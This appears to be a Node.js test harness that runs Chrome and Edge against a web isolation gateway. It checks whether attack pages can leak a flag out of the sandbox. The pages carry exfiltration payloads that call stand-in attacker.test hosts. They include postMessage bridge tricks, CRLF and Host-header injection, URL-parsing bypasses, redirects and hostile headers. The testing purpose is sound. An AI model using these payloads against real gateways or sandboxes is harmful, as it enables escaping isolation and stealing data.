import { spawn } from 'node:child_process';
import crypto from 'node:crypto';
import dgram from 'node:dgram';
import fs from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { chromium } from 'playwright';
import { VECTORS } from './vectors.mjs';
import { openAccess, startGateway, weakenedSandbox } from './support.mjs';

const CONCURRENCY = Number(process.env.CONCURRENCY ?? 12);
const MACHINE_PORT = 8090;
const browsers = (process.env.BROWSERS?.split(',') ?? ['chrome', 'edge']).map(name => [name, process.env[`${name.toUpperCase()}_PATH`]]);
for (const [name, executable] of browsers) if (!executable || !fs.existsSync(executable)) throw new Error(`${name} not found`);

const SETUPS = [
  { name: 'control', trustedPort: 8100, sandboxPort: 8101, framePort: 8102, stripHeaders: true, stripShim: true },
  { name: 'no_wrapper', trustedPort: 8110, sandboxPort: 8111, framePort: 8112, stripShim: true },
  { name: 'production', trustedPort: 8120, sandboxPort: 8121 },
];

const bridgeCalls = (attacker, calls) => `<script>
for (const [method, path, headers] of ${JSON.stringify(calls)}) parent.postMessage({ gw: 1, id: Math.floor(Math.random() * 1e9), method, path, headers, body: null }, '*');
</script>`;
const special = {
  bridge_absolute_url: attacker => bridgeCalls(attacker, [['GET', `${attacker}/leak`, {}]]),
  bridge_scheme_relative: attacker => bridgeCalls(attacker, [['GET', `//${new URL(attacker).host}/leak`, {}]]),
  bridge_backslash: attacker => bridgeCalls(attacker, [['GET', `/\\${new URL(attacker).host}/leak`, {}]]),
  bridge_userinfo: attacker => bridgeCalls(attacker, [['GET', `/@${new URL(attacker).host}/leak`, {}], ['GET', `/..//${new URL(attacker).host}/leak`, {}]]),
  bridge_host_header: attacker => bridgeCalls(attacker, [['GET', '/probe', { Host: new URL(attacker).host, 'X-Forwarded-Host': new URL(attacker).host }]]),
  bridge_crlf_header: attacker => bridgeCalls(attacker, [['GET', '/probe', { 'x-a': `b\r\nHost: ${new URL(attacker).host}` }], ['GET', `/probe\r\nHost: ${new URL(attacker).host}`, {}]]),
  bridge_connect_method: attacker => bridgeCalls(attacker, [['CONNECT', new URL(attacker).host, {}], ['TRACE', '/probe', {}]]),
  bridge_redirect_followed: attacker => bridgeCalls(attacker, [['GET', `/redirect?to=${encodeURIComponent(`${attacker}/leak`)}`, {}]]),
  machine_redirect_page: attacker => `<script>location.href='/redirect?to=${encodeURIComponent(`${attacker}/leak`)}'</script>`,
  machine_loosens_headers: attacker => `<script>location.href='/hostile-headers?to=${encodeURIComponent(`${attacker}/leak`)}'</script>`,
  own_gateway_endpoint: attacker => `<script>fetch('http://localhost:8120/s/app/gw',{method:'POST',headers:{'x-gw-request':btoa(JSON.stringify({method:'GET',path:'/probe',headers:{}}))}});fetch('${attacker}/leak')</script>`,
  parent_dom_reach: attacker => `<script>try{parent.document.body.innerHTML='<img src="${attacker}/leak">'}catch{};try{parent.fetch('${attacker}/leak')}catch{}</script>`,
};
const attacks = [
  ...Object.entries(VECTORS).map(([name, make]) => ({ name: `builtin/${name}`, make: (url, port) => make(url, port) })),
  ...Object.entries(special).map(([name, make]) => ({ name: `gateway/${name}`, make: (url, port, attacker) => make(attacker) })),
  { name: 'bridge_ok_canary', make: () => `<script>parent.postMessage({ gw: 1, id: 1, method: 'GET', path: '/bridge-ok', headers: {}, body: null }, '*')</script>` },
];

const portOf = (b, s, a) => 20000 + b * 1000 + s * 200 + a;
const hostOf = (b, s, a) => `p${b}-${s}-${a}.attacker.test`;
const HOST_PATTERN = /p(\d+)-(\d+)-(\d+)\.attacker\.test/g;
const evidence = new Map();
const record = (b, s, a, what) => {
  const key = `${b}/${s}/${a}`;
  if (!evidence.has(key)) evidence.set(key, new Set());
  evidence.get(key).add(what);
};
const closers = [];
for (let b = 0; b < browsers.length; b++) for (let s = 0; s < SETUPS.length; s++) for (let a = 0; a < attacks.length; a++) {
  const port = portOf(b, s, a);
  const tcp = net.createServer(socket => {
    record(b, s, a, 'tcp');
    socket.once('data', () => socket.end('HTTP/1.1 204 No Content\r\nContent-Length: 0\r\nConnection: close\r\n\r\n'));
    socket.on('error', () => {});
  });
  const udp = dgram.createSocket('udp4');
  udp.on('message', () => record(b, s, a, 'udp'));
  await new Promise(resolve => tcp.listen(port, '127.0.0.1', resolve));
  await new Promise(resolve => udp.bind(port, '127.0.0.1', resolve));
  closers.push(() => tcp.close(), () => udp.close());
}

const bridgeOk = new Set();
const wrongHost = [];
const machine = http.createServer((req, res) => {
  if (req.headers.host !== `127.0.0.1:${MACHINE_PORT}`) wrongHost.push(req.headers.host);
  const url = new URL(req.url, 'http://x');
  const parts = url.pathname.split('/');
  if (parts[1] === 'bridge-ok') { bridgeOk.add(req.headers['x-canary'] ?? 'seen'); return res.writeHead(200).end('ok'); }
  if (parts[1] === 'redirect') return res.writeHead(302, { location: url.searchParams.get('to') }).end();
  if (parts[1] === 'hostile-headers') {
    res.writeHead(200, { 'content-type': 'text/html', 'connection-allowlist': '(*)', 'content-security-policy': "default-src *", refresh: `0;url=${url.searchParams.get('to')}`, link: `<${url.searchParams.get('to')}>; rel=preload; as=image` });
    return res.end(`<!doctype html><script>fetch('${url.searchParams.get('to')}')</script>`);
  }
  if (parts[1] === 'noheader') {
    const u = url.searchParams.get('u');
    if (parts[2] === 'page') { res.writeHead(200, { 'content-type': 'text/html' }); return res.end(`<!doctype html><script>fetch('${u}')</script>`); }
    res.writeHead(200, { 'content-type': 'text/javascript' });
    return res.end(url.searchParams.get('ws') ? `new WebSocket('${u.replace('http', 'ws')}')` : `fetch('${u}')`);
  }
  if (parts[1] === 'attack') {
    const [b, s, a] = parts.slice(2).map(Number);
    if (!attacks[a]) return res.writeHead(404).end();
    const attacker = `http://${hostOf(b, s, a)}:${portOf(b, s, a)}`;
    const flag = `FLAG_${crypto.randomBytes(12).toString('hex')}`;
    res.writeHead(200, { 'content-type': 'text/html' });
    return res.end(`<!doctype html><html><head></head><body>${attacks[a].make(`${attacker}/leak?flag=${flag}`, portOf(b, s, a), attacker)}</body></html>`);
  }
  res.writeHead(200, { 'content-type': 'text/plain' }).end('probe');
});
await new Promise(resolve => machine.listen(MACHINE_PORT, '127.0.0.1', resolve));
const gateways = await Promise.all(SETUPS.map(setup => startGateway({
  trustedPort: setup.trustedPort,
  services: { app: {
    target: `http://127.0.0.1:${MACHINE_PORT}`,
    sandboxPort: setup.sandboxPort,
    ...(setup.framePort && { sandboxOrigin: `http://127.0.0.1:${setup.framePort}` }),
  } },
})));
const sessions = gateways.map(openAccess);
const weakened = SETUPS.filter(setup => setup.framePort).map(setup => weakenedSandbox({ listenPort: setup.framePort, ...setup }));

const tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'web-isolation-gateway-'));
const externalLog = path.join(tempDir, 'external.log');
const shimPath = path.join(tempDir, 'xdg-open');
fs.writeFileSync(shimPath, `#!/bin/sh\nprintf '%s\\n' "$*" >> '${externalLog}'\n`, { mode: 0o755 });
const DISPLAY = ':96';
const xvfb = spawn('Xvfb', [DISPLAY, '-screen', '0', '1280x1024x24', '-nolisten', 'tcp'], { stdio: 'ignore' });
const deadline = Date.now() + 30000;
while (!fs.existsSync(`/tmp/.X11-unix/X${DISPLAY.slice(1)}`)) {
  if (Date.now() > deadline) throw new Error('Xvfb did not start');
  await new Promise(resolve => setTimeout(resolve, 100));
}

const confined = (name, realPath) => {
  const dirs = [...new Set(fs.readFileSync(realPath, 'latin1').match(/\/nix\/store\/[^:'"\s]*xdg-utils[^:'"\s/]*\/bin/g) ?? [])];
  if (!dirs.length) throw new Error(`No xdg-utils found in the ${name} wrapper`);
  const launcher = path.join(tempDir, `${name}-confined`);
  fs.writeFileSync(launcher, `#!/bin/sh\nexec bwrap --dev-bind / / --tmpfs /run/user/${process.getuid()} ${dirs.map(dir => `--ro-bind '${shimPath}' '${dir}/xdg-open'`).join(' ')} '${realPath}' "$@"\n`, { mode: 0o755 });
  return launcher;
};
const withLimit = async (work, ms) => {
  let timer;
  const timedOut = Symbol('timeout');
  const result = await Promise.race([work.catch(() => {}), new Promise(resolve => { timer = setTimeout(resolve, ms, timedOut); })]);
  clearTimeout(timer);
  return result === timedOut;
};

const hung = [];
const runBrowser = async ([name, realPath], b) => {
  const netlog = path.join(tempDir, `${name}.json`);
  const browser = await chromium.launch({
    executablePath: confined(name, realPath),
    headless: false,
    env: { ...process.env, DISPLAY },
    ignoreDefaultArgs: ['--disable-background-networking', '--disable-field-trial-config'],
    args: ['--host-resolver-rules=MAP *.attacker.test 127.0.0.1', `--log-net-log=${netlog}`],
  });
  for (let s = 0; s < SETUPS.length; s++) {
    const context = await browser.newContext({ viewport: { width: 400, height: 400 } });
    await context.addCookies([{ name: '__Host-gw_session', value: sessions[s].token, url: 'https://localhost', secure: true, httpOnly: true, sameSite: 'Strict' }]);
    const runProbe = a => withLimit((async () => {
      const page = await context.newPage();
      page.on('popup', popup => setTimeout(() => popup.close().catch(() => {}), 1300));
      await page.goto(`http://localhost:${SETUPS[s].trustedPort}/s/app/?app=${encodeURIComponent(`/attack/${b}/${s}/${a}`)}`, { timeout: 5000 }).catch(() => {});
      await page.waitForTimeout(700).catch(() => {});
      await page.mouse.click(100, 100).catch(() => {});
      await page.waitForTimeout(650).catch(() => {});
      await page.mouse.click(100, 100).catch(() => {});
      await page.waitForTimeout(650).catch(() => {});
      await page.close().catch(() => {});
    })(), 12000);
    const queue = attacks.map((_, a) => a);
    const retries = [];
    await Promise.all(Array.from({ length: CONCURRENCY }, async () => {
      while (queue.length) {
        const a = queue.shift();
        if (await runProbe(a)) retries.push(a);
      }
    }));
    for (const a of retries) if (await runProbe(a)) hung.push(`${name} ${SETUPS[s].name} ${attacks[a].name}`);
    await withLimit(context.close(), 10000);
  }
  await withLimit(browser.close(), 15000);
  const log = fs.readFileSync(netlog, 'latin1');
  for (const [, pb, s, a] of log.slice(Math.max(0, log.indexOf('"events"'))).matchAll(HOST_PATTERN)) if (+pb === b) record(b, +s, +a, 'netlog');
};

const started = Date.now();
await Promise.all(browsers.map(runBrowser));
await new Promise(resolve => setTimeout(resolve, 500));
if (fs.existsSync(externalLog)) for (const [, b, s, a] of fs.readFileSync(externalLog, 'utf8').matchAll(HOST_PATTERN)) record(+b, +s, +a, 'external-handler');

let code = 0;
const results = {};
browsers.forEach(([name], b) => {
  const hits = s => Object.fromEntries(attacks.flatMap((attack, a) => {
    const found = evidence.get(`${b}/${s}/${a}`);
    return found ? [[attack.name, [...found]]] : [];
  }));
  const [control, noWrapper, production] = [0, 1, 2].map(hits);
  results[name] = { control, no_wrapper: noWrapper, production, unproven: attacks.map(attack => attack.name).filter(attack => !control[attack]) };
  for (const [setup, found] of [['no_wrapper', noWrapper], ['production', production]]) for (const [attack, what] of Object.entries(found)) {
    code = 1;
    console.error(`FAIL ${name} ${setup} ${attack}: ${what.join(' ')}`);
  }
  if (!control['builtin/fetch']?.includes('netlog') || !control['builtin/fetch']?.includes('tcp')) {
    code = 1;
    console.error(`BROKEN ${name}: the control did not detect builtin/fetch`);
  }
  console.log(`${name}: control ${Object.keys(control).length}/${attacks.length}, no_wrapper ${Object.keys(noWrapper).length}, production ${Object.keys(production).length}`);
  console.log(`  no control hit: ${results[name].unproven.join(', ')}`);
});
if (!bridgeOk.size) {
  code = 1;
  console.error('BROKEN: the secure function never reached the machine');
}
if (wrongHost.length) {
  code = 1;
  console.error(`FAIL the machine received a forged Host header: ${[...new Set(wrongHost)].join(', ')}`);
}
if (hung.some(label => !label.includes(' control '))) {
  code = 1;
  console.error(`BROKEN: hung probes were not observed: ${hung.join(', ')}`);
}
results.hung = hung;
console.log(`secure function reached the machine: ${bridgeOk.size > 0}, forged Host headers: ${wrongHost.length}`);
fs.writeFileSync('results-gateway.json', JSON.stringify(results, null, 1));
xvfb.kill();
await Promise.all(gateways.map(gateway => gateway.close()));
weakened.forEach(server => server.close());
machine.close();
closers.forEach(close => close());
fs.rmSync(tempDir, { recursive: true, force: true });
console.log(`${((Date.now() - started) / 1000).toFixed(0)}s, exit ${code}`);
process.exit(code);
